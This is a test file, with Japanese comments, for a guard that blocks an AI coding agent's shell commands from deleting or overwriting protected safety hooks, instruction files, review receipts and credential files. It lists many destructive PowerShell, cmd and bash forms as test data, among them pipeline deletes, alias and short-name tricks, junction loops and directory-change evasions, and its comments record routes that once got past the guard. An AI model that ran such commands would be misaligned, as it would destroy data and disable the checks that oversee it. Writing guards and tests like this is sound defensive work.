    const started = performance.now();
    const reason = await productShellDenial(root, command, { cwd: root }, 'powershell');
    const elapsed = performance.now() - started;
    t.diagnostic(`powershell ${command.length} 文字: ${Math.round(elapsed)}ms`);
    assert.ok(elapsed < 2000, `${Math.round(elapsed)}ms`);
    assert.match(reason ?? '', /場所の候補.*多すぎる/, command.slice(-60));
  }
});

// PowerShell ではパイプの値が受け手の -Path・-LiteralPath に束縛され、引数に対象を書かなくても前の段のファイルを消す・移す・書き換える。
// 判定は対象を引数からだけ読んでいたので、書き込み先が 0 件になり何も決めなかった。前の段から読めた対象を、引数で書いた時と同じ理由で止める。
test('パイプの入力で渡す保護したパスの削除・移動・改名・書き換えを、引数の形と同じ理由で止める', async t => {
  const root = await fixture(t);
  const deny = async (piped, written) => {
    const expected = await productShellDenial(root, written, { cwd: root }, 'powershell');
    assert.ok(expected, `引数の形が止まる前提: ${written}`);
    const actual = await productShellDenial(root, piped, { cwd: root }, 'powershell');
    // Get-ChildItem の一覧の下にある保護したパスで止めた時は、同じ理由の文に「一覧の下にある。範囲を絞れば通る」を添える。
    if (/^(?:gci|Get-ChildItem)\b/i.test(piped) && actual !== expected) {
      assert.ok(actual?.startsWith(expected) && /(?:一覧の下に、このパスがあります|一覧には、型に合う名前のこのパスが入りえます)。範囲を絞れば通ります/.test(actual), `powershell: ${piped} → ${actual}`);
    } else assert.equal(actual, expected, `powershell: ${piped}`);
  };
  const hook = 'Remove-Item tools/agent-hook.mjs';
  for (const [piped, written] of [
    ["'.claude/settings.json' | Remove-Item", 'Remove-Item .claude/settings.json'],
    ['Get-Item tools/agent-hook.mjs | Remove-Item', hook],
    ['Get-Item tools/agent-hook.mjs | Move-Item -Destination x.mjs', hook],
    ['Get-Item tools/agent-hook.mjs | Clear-Content', hook],
    ['Get-Item tools/agent-hook.mjs | Set-Content -Value x', hook],
    ['Get-Item tools/agent-hook.mjs | Add-Content -Value x', hook],
    ['Get-Item AGENTS.md | Rename-Item -NewName x.md', 'Remove-Item AGENTS.md'],
    ['gci .harness/runtime/conversation | ri', 'Remove-Item .harness/runtime/conversation'],
    ['Resolve-Path .claude/settings.json | Remove-Item', 'Remove-Item .claude/settings.json'],
    ['Get-ChildItem .harness -Recurse | Remove-Item', 'Remove-Item .harness'],
    // 最上位の一覧は、最上位の指示ファイル・安全装置を消す。
    ['Get-ChildItem | Remove-Item', 'Remove-Item AGENTS.md'],
    ['gci -Filter *.md | ri', 'Remove-Item AGENTS.md'],
    ['Get-ChildItem tools | Sort-Object | Select-Object -First 1 | Remove-Item', 'Remove-Item tools'],
    ['gci .claude | Where-Object Name -eq settings.json | ri', 'Remove-Item .claude'],
    ["'tools/agent-hook.mjs','apps/a.txt' | rm", hook],
    // 子のフォルダーを消すとその下も消えるので、下に保護したパスがあるフォルダーの一覧も止める。-Recurse の時は道の途中の名前も型に当てる。
    ['gci work | ri', 'Remove-Item work/tasks'],
    // 保護したフォルダーの中の名前は決まっていないので、-Recurse の型は合うものがあるとみなす。
    ['gci -Recurse -Filter settings.json | ri', 'Remove-Item tools'],
    ['gci -Include agent-hook.mjs -Recurse | Remove-Item', 'Remove-Item tools'],
    ['gci .vscode -Filter settings.json | ri', 'Remove-Item .vscode/settings.json'],
    ['"tools/agent-hook.mjs" | Remove-Item', hook],
    ['Get-Item -LiteralPath tools/agent-hook.mjs | Remove-Item -Force', hook],
  ]) await deny(piped, written);
  // 別名と、略さない名前の大文字・小文字の揺れ。
  const extra = { 'move-item': ' -Destination x.mjs', mi: ' -Destination x.mjs', move: ' -Destination x.mjs', mv: ' -Destination x.mjs',
    'rename-item': ' -NewName x.mjs', rni: ' -NewName x.mjs', ren: ' -NewName x.mjs', 'set-content': ' -Value x', sc: ' -Value x', 'add-content': ' -Value x', ac: ' -Value x' };
  for (const receiver of ['Remove-Item', 'ri', 'rm', 'del', 'erase', 'rd', 'rmdir', 'Move-Item', 'mi', 'mv', 'move', 'Rename-Item', 'rni', 'ren',
    'Clear-Content', 'clc', 'Set-Content', 'sc', 'Add-Content', 'ac', 'REMOVE-ITEM', 'remove-item', 'Remove-ITEM', 'RI', 'MOVE-ITEM', 'rename-ITEM', 'CLEAR-CONTENT', 'set-CONTENT', 'ADD-content']) {
    await deny(`Get-Item tools/agent-hook.mjs | ${receiver}${extra[receiver.toLowerCase()] ?? ''}`, hook);
    await deny(`'tools/agent-hook.mjs' | ${receiver}${extra[receiver.toLowerCase()] ?? ''}`, hook);
  }
});

test('パイプの入力で渡す製品のファイル・保護していないフォルダーの一覧と、引数に対象のある受け手・範囲外の受け手は止めない', async t => {
  const root = await fixture(t);
  for (const command of [
    'Get-ChildItem apps | Select-Object Name', 'Get-ChildItem apps -Recurse -Filter *.ts | Select-Object -First 20 FullName,Length',
    'Get-Content a.txt -Encoding utf8 | Select-Object -First 5', 'gci tmp | Remove-Item', 'gci tmp -Filter *.log | ri', 'gci -Filter *.log | ri',
    "'apps/old.txt' | Remove-Item", 'gi apps/a.txt | Move-Item -Destination apps/archive/', 'Get-Content a.txt | Set-Content b.txt',
    "'tools/agent-hook.mjs' | Set-Content apps/x.txt", "'x' | Out-File apps/out.txt", 'gci dist -Recurse | ri',
    'Get-ChildItem | Select-Object Name', 'Get-ChildItem | Where-Object Length -gt 0 | Sort-Object Name', 'Get-Content x | Select-String y',
  ]) assert.equal(await productShellDenial(root, command, { cwd: root }, 'powershell'), null, `powershell: ${command}`);
  // bash・cmd のパイプは対象にしない（PowerShell の束縛ではない）。
  assert.equal(await productShellDenial(root, "echo tools/agent-hook.mjs | rm", { cwd: root }, 'bash'), null);
  assert.equal(await productShellDenial(root, 'echo tools\\agent-hook.mjs | del', { cwd: root }, 'cmd'), null);
});

test('パイプの入力を受ける書き込みを 300 段並べても 2 秒未満で返る', async t => {
  const root = await fixture(t);
  for (const [command, expected] of [
    [Array.from({ length: 300 }, (_, index) => `'d${index}' | `).join('') + 'Remove-Item', null],
    [Array.from({ length: 300 }, () => 'gci x | Sort-Object | ').join('') + 'Remove-Item', null],
    // 一覧の段がさらに前の段から値を受ける形は読めない（関門に任せる）。一覧の段の後ろに絞り込むだけの段を 300 並べた形は読んで止める。
    [Array.from({ length: 300 }, () => 'gci tools | Sort-Object | ').join('') + 'Remove-Item', null],
    ['gci tools' + ' | Sort-Object'.repeat(300) + ' | Remove-Item', /シェルからも/],
  ]) {
    const started = performance.now();
    const reason = await productShellDenial(root, command, { cwd: root }, 'powershell');
    const elapsed = performance.now() - started;
    t.diagnostic(`powershell ${command.length} 文字: ${Math.round(elapsed)}ms`);
    assert.ok(elapsed < 2000, `${Math.round(elapsed)}ms`);
    if (expected) assert.match(reason ?? '', expected); else assert.equal(reason, null);
  }
});

// 一覧のフォルダーが案件の根の祖先（..）なら根のフォルダー自身が渡り、-Recurse なら根の中の保護したパスも渡る。根の外の一覧でも、
// 型で絞った一覧は実際のファイルを歩き、どこでも守る設定（.databrickscfg・.claude/settings.json・*.code-workspace）の実物があれば止める。
// 実物が無ければ通す。根の外を絞らずに渡す一覧は関門が承認に回す（ここでは null）。
test('パイプで渡す一覧が案件の根の祖先・根の外の時も、根の中の保護したパスとどこでも守る設定を止める', async t => {
  const root = await fixture(t);
  await mkdir(join(root, 'apps'), { recursive: true });
  await put(root, 'AGENTS.md', 'x');
  const base = await realpath(tmpdir()), outside = await mkdtemp(join(base, 'harness-edit-records-outside-'));
  const homes = await mkdtemp(join(base, 'harness-edit-records-home-'));
  t.after(async () => {
    for (const made of [outside, homes]) { assert.ok(made.startsWith(base + sep)); await rm(made, { recursive: true, force: true }); }
  });
  for (const name of ['.databrickscfg', '.claude/settings.json', 'a.log', 'x.code-workspace']) await put(outside, name, 'x');
  // 仮のホーム: with には .databrickscfg の実物を置き、without には置かない。
  await put(homes, 'with/.databrickscfg', 'x');
  await put(homes, 'without/a.txt', 'x');
  const at = (cwd, command) => productShellDenial(root, command, { cwd }, 'powershell');
  const inHome = async (home, command) => {
    const saved = { USERPROFILE: process.env.USERPROFILE, HOME: process.env.HOME };
    process.env.USERPROFILE = home; process.env.HOME = home;
    try { assert.equal(homedir(), home); return await at(root, command); } finally {
      for (const [key, value] of Object.entries(saved)) { if (value === undefined) delete process.env[key]; else process.env[key] = value; }
    }
  };
  assert.match(await inHome(join(homes, 'with'), 'gci ~ -Force -Filter .databrickscfg | ri') ?? '', /Databricksの資格情報.*このパスがあります/);
  assert.equal(await inHome(join(homes, 'without'), 'gci ~ -Force -Filter .databrickscfg | ri'), null);
  const slashRoot = root.replaceAll('\\', '/'), slashOutside = outside.replaceAll('\\', '/');
  for (const [cwd, command, reason] of [
    [root, 'gci .. -Recurse -Filter agent-hook.mjs | ri', /「tools」.*シェルからも.*範囲を絞れば通ります/],
    [root, 'gci .. -Recurse | ri', /案件のフォルダー自身/],
    [root, 'gci .. | ri', /案件のフォルダー自身/],
    [root, `gci ${slashRoot}/.. -Recurse -Filter AGENTS.md | ri`, /「AGENTS\.md」.*シェルからも/],
    [join(root, 'apps'), 'gci ../.. -Recurse -Filter settings.json | ri', /シェルからも/],
    [root, `gci ${slashOutside} -Force -Filter .databrickscfg | ri`, /Databricksの資格情報.*範囲を絞れば通ります/],
    [root, `gci ${slashOutside} -Recurse -Filter settings.json | ri`, /Databricksの資格情報/],
    [root, `gci ${slashOutside} -Include *.code-workspace | ri`, /Databricksの資格情報/],
  ]) assert.match(await at(cwd, command) ?? '', reason, command);
  // 根の外で、守る名前に合わない型の一覧と、守る名前に合う型でも実物の無い一覧は通す。絞らない一覧は関門が承認に回す（細かい判定は何も決めない）。
  for (const command of [`gci ${slashOutside} -Filter *.log | ri`, `gci ${slashOutside} | ri`, `gci ${slashOutside} -Recurse | ri`,
    `gci ${slashOutside} -Filter *.json | ri`, `gci ${slashOutside}/.claude -Filter *.code-workspace | ri`]) {
    assert.equal(await at(root, command), null, command);
  }
});

// 一覧の判定は PROTECTED・SENSITIVE_ANYWHERE の名前の型と食い違わない: 実際にあるファイル（下の指示ファイル・受領証・設定）を歩いて止める。
// どこでも守る名前は、型が合うだけでは止めず、実物がある時に止める。-Recurse の一覧の下の保護したフォルダーは型にかかわらず止める。
test('パイプで渡す一覧の下のどこでも守る名前と、実際にある保護したファイルを止め、中に保護した名前の無い一覧は通す', async t => {
  const root = await fixture(t);
  for (const name of ['apps/a.txt', 'apps/sub/AGENTS.md', 'apps/.claude/settings.json', 'work/reviews/r1/a.receipt.json', 'work/reviews/draft.json', 'x.code-workspace',
    'work/reviews/x.receipt.json', 'tmp/x.log', 'dist/x.js', 'dist/assets/y.css', 'docs/a.md', 'docs/CLAUDE.md']) await put(root, name, 'x');
  for (const [command, reason] of [
    ['gci apps -Recurse -Filter AGENTS.md | ri', /「apps\/sub\/AGENTS\.md」/],
    ['gci apps -Recurse -Include AGENTS.md,CLAUDE.md | ri', /「apps\/sub\/AGENTS\.md」/],
    ['Get-ChildItem -Filter AGENTS.md -Recurse -Path apps | Remove-Item', /「apps\/sub\/AGENTS\.md」/],
    ['gci docs -Filter CLAUDE.md | ri', /「docs\/CLAUDE\.md」/],
    ['gci work/reviews/r1 | ri', /「work\/reviews\/r1\/a\.receipt\.json」/],
    ['gci work/reviews -Recurse -Filter *.receipt.json | ri', /receipt\.json」/],
    // work/reviews の直下の受領証の実物は、*.json の型に合う（下書きだけを消すなら名前で指す）。
    ['gci work/reviews -Filter *.json | ri', /「work\/reviews\/x\.receipt\.json」/],
    ['gci work/reviews -Filter *.receipt.json | ri', /「work\/reviews\/x\.receipt\.json」/],
    ['gci -Recurse -Filter *.task-receipt.json | ri', /「tools」/],
    ['gci -Filter *.code-workspace | ri', /Databricksの資格情報/],
    ['gci -Include *.code-workspace | ri', /Databricksの資格情報/],
    ['gci apps/.claude | ri', /Databricksの資格情報/],
    ['gci apps -Recurse -Filter settings.json | ri', /Databricksの資格情報/],
    ['gci apps | ri', /「apps\/sub\/AGENTS\.md」/],
    ['gci apps -Recurse | Remove-Item', /「apps\/sub\/AGENTS\.md」/],
    // -Recurse の一覧の下に保護したフォルダー（tools など）がある時は型にかかわらず止め、範囲を絞れば通ると添える。
    ['gci -Recurse -Filter *.log | ri', /「tools」.*範囲を絞れば通ります/],
    ['gci work -Recurse -Filter *.json | ri', /「work\/tasks」|work\/reviews/],
  ]) {
    const actual = await productShellDenial(root, command, { cwd: root }, 'powershell');
    assert.match(actual ?? '', reason, command);
    assert.match(actual ?? '', /範囲を絞れば通ります/, command);
  }
  for (const command of ['gci dist -Recurse | ri', 'gci dist | Remove-Item', 'gci tmp | Remove-Item', 'gci tmp -Filter *.log | ri', 'gci -Filter *.log | ri',
    'gci apps -Filter *.txt | ri', 'gci work/reviews -Filter draft.json | ri', "'apps/old.txt' | Remove-Item", 'gi apps/a.txt | Move-Item -Destination apps/archive/']) {
    assert.equal(await productShellDenial(root, command, { cwd: root }, 'powershell'), null, command);
  }
});

test('パイプで渡す一覧の下のファイルが上限を超えたら、範囲を絞るよう書いて止め、絞った一覧は通す', async t => {
  const root = await fixture(t);
  await mkdir(join(root, 'big'), { recursive: true });
  for (let start = 0; start < 5001; start += 500) {
    await Promise.all(Array.from({ length: Math.min(500, 5001 - start) }, (_, index) => writeFile(join(root, 'big', `f${start + index}.txt`), '')));
  }
  await put(root, 'big/sub/a.txt', 'x');
  assert.match(await productShellDenial(root, 'gci big | ri', { cwd: root }, 'powershell') ?? '', /5000 件を超える.*範囲を絞って/);
  assert.match(await productShellDenial(root, 'gci big -Recurse | ri', { cwd: root }, 'powershell') ?? '', /範囲を絞って/);
  // -Recurse の無い一覧で型に合わない子も、型に当てる手間がかかるので上限に数える。
  assert.match(await productShellDenial(root, 'gci big -Filter *.zzz | ri', { cwd: root }, 'powershell') ?? '', /5000 件を超える.*範囲を絞って/);
  // 下のフォルダーを指して絞った一覧は通す。
  assert.equal(await productShellDenial(root, 'gci big/sub | ri', { cwd: root }, 'powershell'), null);
  assert.equal(await productShellDenial(root, 'gci big/sub -Recurse -Filter *.txt | ri', { cwd: root }, 'powershell'), null);
});

// 1 回の判定の中で、同じフォルダーは型を変えて何度並べても 1 度だけ読む。
test('パイプで渡す一覧の下のフォルダーは、1 回の判定の中で型を変えて並べても 1 度だけ読む', async t => {
  const root = await fixture(t);
  for (let index = 0; index < 10; index += 1) await put(root, `deep2/d${index}/a${index}.txt`, 'x');
  const reads = new Map();
  const readDirectory = path => {
    const key = path.replaceAll('\\', '/').replace(/\/+$/, '').toLowerCase();
    reads.set(key, (reads.get(key) ?? 0) + 1);
    return readdirSync(path, { withFileTypes: true });
  };
  const command = ['a*', 'b*', 'd1*', '*.txt', '*'].map(pattern => `gci deep2 -Recurse -Filter '${pattern}' | ri`).join('; ') + '; gci ./deep2 -Recurse | ri; gci deep2 | ri';
  assert.equal(await productShellDenial(root, command, { cwd: root }, 'powershell', { readDirectory }), null);
  assert.equal(reads.size, 11, [...reads.keys()].join(', '));
  assert.deepEqual([...new Set(reads.values())], [1]);
});

// ファイルシステムの -Filter は Win32 の決まりで合わせる（? は 0 文字にも合う、型の末尾の空白と . を落とし、末尾の . は拡張子の無い名前、
// 3 文字の拡張子の型はその 3 文字で始まる拡張子、8.3 形式の短い名前は近似の候補）。PowerShell の照合では合わない型でも、Win32 の照合で合えば止める。
test('パイプで渡す一覧の -Filter は Win32 の緩い照合でも当て、保護したパスに合う型を止める', async t => {
  const root = await fixture(t);
  for (const name of ['AGENTS.md', 'x.code-workspace', 'work/reviews/r1/a.receipt.json', 'apps/a.txt', 'apps/.claude/settings.json', 'tmp/x.log', 'dist/x.js', 'dist/x.js.map']) await put(root, name, 'x');
  for (const [command, reason] of [
    ["gci -Filter 'AGENTS.md?' | ri", /「AGENTS\.md」/],
    ["gci -Filter 'product.config.json?' | ri", /「product\.config\.json」/],
    ["gci -Filter 'x.code-workspace?' | ri", /Databricksの資格情報/],
    ["gci -Filter 'tools.' | ri", /「tools」/],
    // 型の末尾の空白と . は落としてから照合する。
    ["gci -Filter 'AGENTS.md ' | ri", /「AGENTS\.md」/],
    ["gci -Filter 'tools. ' | ri", /「tools」/],
    ["gci -Filter 'tools .' | ri", /「tools」/],
    // 型の終わりの「. と * ?」は名前の終わりにも合う（tools.* は tools に合う）。
    ["gci -Filter 'tools.*' | ri", /「tools」/],
    ["gci -Filter '.github.*' | ri", /「\.github」/],
    ["gci -Filter 'tool?.?' | ri", /「tools」/],
    // . の直前の * は最後の . を越えないので、*.? は拡張子の無い tools に合い、AGENTS.md には合わない。
    ["gci -Filter '*.?' | ri", /「tools」/],
    ["gci work/reviews/r1 -Filter 'a.receipt.json?' | ri", /「work\/reviews\/r1\/a\.receipt\.json」/],
    ["gci apps -Recurse -Filter 'settings.json?' | ri", /Databricksの資格情報/],
    ["gci apps -Recurse -Filter '*.jso' | ri", /Databricksの資格情報/],
    // 8.3 形式の短い名前の近似: settings.json は SETTIN~1.JSO、product.config.json は PRODUC~1.JSO（数字は 1〜4 のどれでも）。
    ["gci apps -Recurse -Filter 'SETTIN~1.JSO' | ri", /Databricksの資格情報/],
    ["gci apps -Recurse -Filter 'SETTIN~3.*' | ri", /Databricksの資格情報/],
    ["gci -Filter '*1.*' | ri", /シェルからも/],
    ["gci -Filter 'PRODUC~2.JSO' | ri", /「product\.config\.json」/],
  ]) assert.match(await productShellDenial(root, command, { cwd: root }, 'powershell') ?? '', reason, command);
  // -Include は PowerShell の照合のまま。止めすぎない形は今どおり。短い名前に合いえない ~ の型は、何にでも合う扱いにしない。
  for (const command of ["gci -Include 'AGENTS.md?' | ri", 'gci tmp -Filter *.log | ri', 'gci dist -Recurse -Filter *.map | ri', 'gci -Filter *.log | ri',
    "gci tmp -Filter 'x?.log' | ri", "gci tmp -Filter '*~' | ri", "gci tmp -Filter '~*' | ri", "gci tmp -Filter '*.md~' | ri", "gci apps -Filter '*~' | ri",
    "gci apps -Recurse -Filter 'SETTIN~5.JSO' | ri", "gci tmp -Filter 'x.log.*' | ri", "gci tmp -Filter '*.?' | ri"]) {
    assert.equal(await productShellDenial(root, command, { cwd: root }, 'powershell'), null, command);
  }
  // -Filter に < > " を含む型は、どれが出るかを読み切れないので細かい判定では決めない（関門が承認に回す）。
  for (const command of ["gci -Filter 'AGENTS<' | ri", "gci -Filter 'x>md' | ri", `gci -Filter 'tools"' | ri`]) {
    assert.equal(await productShellDenial(root, command, { cwd: root }, 'powershell'), null, command);
  }
});

// どこでも守る名前（指示ファイル・*.code-workspace・.claude.json など）は、根の内側・根の祖先の一覧でも、型が合うだけでは止めない。
// 実際のファイルを歩いて実物がある時だけ止める。
test('パイプで渡す一覧は、どこでも守る名前に型が合うだけでは止めず、実物の無い一覧を通す', async t => {
  const root = await fixture(t);
  for (const name of ['tmp/x.log', 'logs/a.log', 'dist/x.js', 'dist/sub/y.js.map', 'web/a.json']) await put(root, name, 'x');
  for (const command of ["gci tmp -Filter '*' | ri", "gci logs -Filter 'a*' | ri", "gci tmp -Filter 'build*' | ri", "gci dist -Filter 'main*' | ri",
    "gci tmp -Filter 'x.log.*' | ri", "gci web -Filter '*.json' | ri", "gci dist -Recurse -Filter '*.js*' | ri", "gci apps2 -Filter *.md | ri"]) {
    assert.equal(await productShellDenial(root, command, { cwd: root }, 'powershell'), null, command);
  }
  // 実物を置けば止まる。
  for (const [name, command, reason] of [
    ['tmp/AGENTS.md', "gci tmp -Filter '*' | ri", /「tmp\/AGENTS\.md」.*このパスがあります/],
    ['tmp/build.code-workspace', "gci tmp -Filter 'build*' | ri", /Databricksの資格情報.*このパスがあります/],
    ['web/.claude.json', "gci web -Filter '*.json' | ri", /Databricksの資格情報.*このパスがあります/],
  ]) {
    await put(root, name, 'x');
    assert.match(await productShellDenial(root, command, { cwd: root }, 'powershell') ?? '', reason, command);
  }
});

// 実物を見つけて止めた時は「このパスがあります」、名前の型だけで止めた時（決まった場所・凍結の対象）は「型に合う名前のこのパスが入りえます」と
// 書き分ける。どこでも守る名前は実物がある時だけ止める（実物の無い apps2 の *.md は通る）。
test('パイプで渡す一覧で止めた理由は、実物を見つけた時と名前の型だけの時で書き分ける', async t => {
  const root = await fixture(t);
  await put(root, 'apps/sub/AGENTS.md', 'x');
  const reason = command => productShellDenial(root, command, { cwd: root }, 'powershell');
  assert.equal(await reason('gci apps2 -Filter *.md | ri'), null);
  await put(root, 'apps2/AGENTS.md', 'x');
  assert.match(await reason('gci apps2 -Filter *.md | ri') ?? '', /「apps2\/AGENTS\.md」.*一覧の下に、このパスがあります。範囲を絞れば通ります/);
  assert.match(await reason('gci apps | ri') ?? '', /「apps\/sub\/AGENTS\.md」.*一覧の下に、このパスがあります。範囲を絞れば通ります/);
  assert.match(await reason('gci work | ri') ?? '', /「work\/tasks」.*入りえます/);
  await mkdir(join(root, 'work/tasks'), { recursive: true });
  assert.match(await reason('gci work | ri') ?? '', /「work\/tasks」.*このパスがあります/);
});

// リンク・ジャンクションの入口は実体の場所でも確かめ、-Recurse の時は実体が保護したパス・その祖先・案件の根なら止める。
// 実体のパスの訪問済みの集合で、輪になったリンクでも止まる。
test('パイプで渡す一覧の下のリンク・ジャンクションの先の保護したパスを止め、輪になったリンクでも終わる', async t => {
  const root = await fixture(t);
  await mkdir(join(root, 'links'), { recursive: true });
  await mkdir(join(root, 'plain/sub'), { recursive: true });
  try {
    await symlink(join(root, 'tools'), join(root, 'links', 'tl'), 'junction');
    await symlink(join(root, 'links'), join(root, 'links', 'loop'), 'junction');
    await symlink(root, join(root, 'plain', 'up'), 'junction');
  } catch (error) {
    t.skip(`リンクを作れない環境（${error.code}）`);
    return;
  }
  for (const [command, reason] of [
    ['gci links -Filter tl | ri', /「tools」/],
    ['gci links | ri', /「tools」/],
    ['gci links -Recurse -Filter agent-hook.mjs | ri', /「tools」/],
    ['gci links/loop -Recurse -Filter nothing.txt | ri', /「tools」/],
    ['gi links/tl | ri', /「tools」/],
    ['gci plain -Recurse -Filter nothing.txt | ri', /案件のフォルダー自身/],
  ]) assert.match(await productShellDenial(root, command, { cwd: root }, 'powershell') ?? '', reason, command);
  // リンクの無い下のフォルダーの一覧は通す。
  assert.equal(await productShellDenial(root, 'gci plain/sub -Recurse | ri', { cwd: root }, 'powershell'), null);
});

// 1 回の判定の中で、書き方を変えて同じフォルダーを並べても 2 回は歩かず、歩く件数の上限は一覧どうしで分け合う。
test('パイプで渡す一覧を書き方を変えて 30 本並べても 2 秒未満で返り、歩く件数の上限を一覧どうしで分け合う', async t => {
  const root = await fixture(t);
  for (let start = 0; start < 4990; start += 500) {
    await Promise.all(Array.from({ length: Math.min(500, 4990 - start) }, (_, index) => mkdir(join(root, 'deep', `d${start + index}`), { recursive: true })));
  }
  const B = String.fromCharCode(92);
  const spellings = ['deep', './deep', 'deep/', `deep${B}`, `.${B}deep`, 'deep/.', 'deep/./', './deep/', 'deep//', `.${B}deep${B}`];
  const forms = process.platform === 'win32' ? [...spellings, 'DEEP', 'Deep', 'dEep', 'deEp', 'deeP', './DEEP', './Deep', 'DEEP/', 'Deep/', `.${B}DEEP`, `.${B}Deep`, `DEEP${B}`, `Deep${B}`, 'dEEp', 'DeEp', 'DeeP', 'dEeP', 'deEP', 'DEep', 'dEEP'] : [...spellings, ...spellings, ...spellings];
  const command = forms.slice(0, 30).map(spelling => `gci ${spelling} -Recurse | ri`).join('; ');
  const started = performance.now();
  const reason = await productShellDenial(root, command, { cwd: root }, 'powershell');
  const elapsed = performance.now() - started;
  t.diagnostic(`30 本: ${Math.round(elapsed)}ms`);
  assert.ok(elapsed < 2000, `${Math.round(elapsed)}ms`);
  assert.equal(reason, null);
  // 別の型の一覧を足すと、歩く件数を分け合うので上限を超えて止まる。
  assert.match(await productShellDenial(root, 'gci deep -Recurse | ri; gci deep -Recurse -Filter d1? | ri', { cwd: root }, 'powershell') ?? '', /合わせて 5000 件を超える.*範囲を絞って/);
});

// cmd は語の先頭の @ を外して実行する（2026-11-08 手元の cmd で観測）。
test('cmd の先頭の @ を付けた削除・上書きと、@cd の後の削除で安全装置を消す形を止める（bash・PowerShell からの cmd /c @del も）', async t => {
  const root = await fixture(t);
  await mkdir(join(root, 'apps/x'), { recursive: true });
  const deny = async (command, shell, cwd = root) => assert.match(await productShellDenial(root, command, { cwd }, shell) ?? '', /シェルからも/, `${shell}: ${command}`);
  for (const command of ['@del tools\\agent-hook.mjs', '@rd /s /q tools', 'echo y & @del tools\\agent-hook.mjs', '@@del tools\\agent-hook.mjs', '@ del tools\\agent-hook.mjs',
    '@erase tools\\agent-hook.mjs', '@copy nul tools\\agent-hook.mjs', '@move tools\\agent-hook.mjs y', '(@del tools\\agent-hook.mjs)']) {
    await deny(command, 'cmd');
  }
  for (const command of ['@cd ..\\.. & del tools\\agent-hook.mjs', '@cd..\\.. & del tools\\agent-hook.mjs', '@cd.. & @cd.. & del tools\\agent-hook.mjs']) await deny(command, 'cmd', join(root, 'apps/x'));
  await deny('cmd /c @del tools\\agent-hook.mjs', 'powershell');
  await deny('cmd /c "@del tools\\agent-hook.mjs"', 'powershell');
  await deny("cmd /c '@del tools\\agent-hook.mjs'", 'bash');
  await deny('cmd /c "@del tools\\\\agent-hook.mjs"', 'bash');
  // 止めすぎない: @cd で無害な apps\x へ移った後の削除は、移った先（保護対象は無い）として通す。
  assert.equal(await productShellDenial(root, '@cd apps\\x & del harness\\router.json', { cwd: root }, 'cmd'), null);
});

// PowerShell の代入の右側の呼出し演算子（$x = & "cd.."・[void](& "cd..")）は親へ移る（Windows PowerShell 5.1 で観測）。
test('PowerShell の代入の右側の & "cd.." で最上位へ移った後の安全装置の削除を止める', async t => {
  const root = await fixture(t);
  await mkdir(join(root, 'apps/x'), { recursive: true });
  const below = join(root, 'apps/x');
  for (const form of ['$x = & "cd.."; $y = & "cd.."', "$x = & 'cd..'; $y = & 'cd..'", '$x=& "cd.."; $y=& "cd.."', '[string]$x = & "cd.."; [string]$y = & "cd.."',
    '$x += & "cd.."; $y += & "cd.."', '[void](& "cd.."); [void](& "cd..")']) {
    const command = `${form}; Remove-Item tools\\agent-hook.mjs`;
    assert.match(await productShellDenial(root, command, { cwd: below }, 'powershell') ?? '', /シェルからも/, command);
  }
  // 止めすぎない: 代入の右側の & "cd\"（ドライブの根へ移る）の後の相対パスの削除は、案件の外として通す（& "cd.."; del … と同じ考え方）。
  assert.equal(await productShellDenial(root, '$null = & "cd\\"; Remove-Item tools\\agent-hook.mjs', { cwd: root }, 'powershell'), null);
});

// 代入でない = の後ろの &（echo a= & はバックグラウンドジョブ）・. （a=. はコマンド名）の後ろの "cd.." は移らない。
test('代入でない = の後ろの & "cd.."・. "cd.." の後の安全装置の削除を、元の場所で止める', async t => {
  const root = await fixture(t);
  for (const form of ['echo a= & "cd.."; ', 'Write-Output a=& "cd.."; ', 'git config x= & "cd.."; git config x= & "cd.."; ', 'echo -a= & "cd.."; ',
    'a=& "cd.."; a=& "cd.."; ', 'a=. "cd.."; a=. "cd.."; ', 'echo $x= & "cd.."; ']) {
    const command = `${form}Remove-Item tools\\agent-hook.mjs`;
    assert.match(await productShellDenial(root, command, { cwd: root }, 'powershell') ?? '', /シェルからも/, command);
  }
});

// cmd の @"del"・@"cmd" などを here-string の開始と読まず、@ を外したプログラムとして読む。
test('cmd の @"…" を付けた削除と、@"cmd"・@"powershell" を通した削除で安全装置を消す形を止める', async t => {
  const root = await fixture(t);
  for (const command of ['@"del" tools\\agent-hook.mjs', '@"cmd" /c del tools\\agent-hook.mjs', '@"C:\\Windows\\System32\\cmd.exe" /c del tools\\agent-hook.mjs',
    '@"powershell" -c Remove-Item tools\\agent-hook.mjs', 'echo y & @"del" tools\\agent-hook.mjs']) {
    assert.match(await productShellDenial(root, command, { cwd: root }, 'cmd') ?? '', /シェルからも/, `cmd: ${command}`);
  }
  assert.match(await productShellDenial(root, `cmd /c '@"del" tools\\agent-hook.mjs'`, { cwd: root }, 'bash') ?? '', /シェルからも/, 'bash: cmd /c @"del"');
});

// 外部プログラムの前置き（env・nohup・timeout・sudo・nice など）の後ろの cd は場所を動かさず（Git Bash は「'cd': No such file or directory」）、
// PowerShell の Start-Job・Start-ThreadJob・sajb の { } の中の Set-Location も外を動かさない。今までは移ったと読み、元の場所からの安全装置の削除を通していた。
test('外部プログラムの前置きの後ろの cd では場所が動かず、元の場所からの安全装置の削除を止め、移った先と読む削除は止めない', async t => {
  const root = await fixture(t);
  await mkdir(join(root, 'apps/x'), { recursive: true });
  const below = join(root, 'apps/x');
  const judge = (command, cwd) => productShellDenial(root, command, { cwd }, 'bash');
  for (const prefix of ['env', 'nohup', 'timeout 5', 'sudo', 'nice']) {
    assert.match(await judge(`${prefix} cd apps/x; rm tools/agent-hook.mjs`, root) ?? '', /シェルからも/, prefix);
  }
  assert.equal(await judge('env cd apps/x; rm ../../tools/agent-hook.mjs', root), null);
  for (const prefix of ['env', 'sudo']) assert.equal(await judge(`${prefix} cd ../..; rm tools/agent-hook.mjs`, below), null, prefix);
  // シェルの中で実行する builtin の cd は今までどおり移る。
  assert.match(await judge('builtin cd ../..; rm tools/agent-hook.mjs', below) ?? '', /シェルからも/);
});

test('Start-Job の { } の中の Set-Location は外を動かさず、中の削除は親の場所・中の Set-Location・-WorkingDirectory で判定する', async t => {
  const root = await fixture(t);
  await mkdir(join(root, 'apps/x'), { recursive: true });
  const below = join(root, 'apps/x');
  const judge = (command, cwd) => productShellDenial(root, command, { cwd }, 'powershell');
  const denied = async (command, cwd) => assert.match(await judge(command, cwd) ?? '', /シェルからも/, `${cwd === root ? 'root' : 'apps/x'}: ${command}`);
  for (const runner of ['Start-Job', 'Start-ThreadJob', 'sajb']) await denied(`${runner} { Set-Location apps\\x }; Remove-Item tools\\agent-hook.mjs`, root);
  // ローカルの Invoke-Command・& { } は外を動かす（apps/x からの削除なので止めない）。
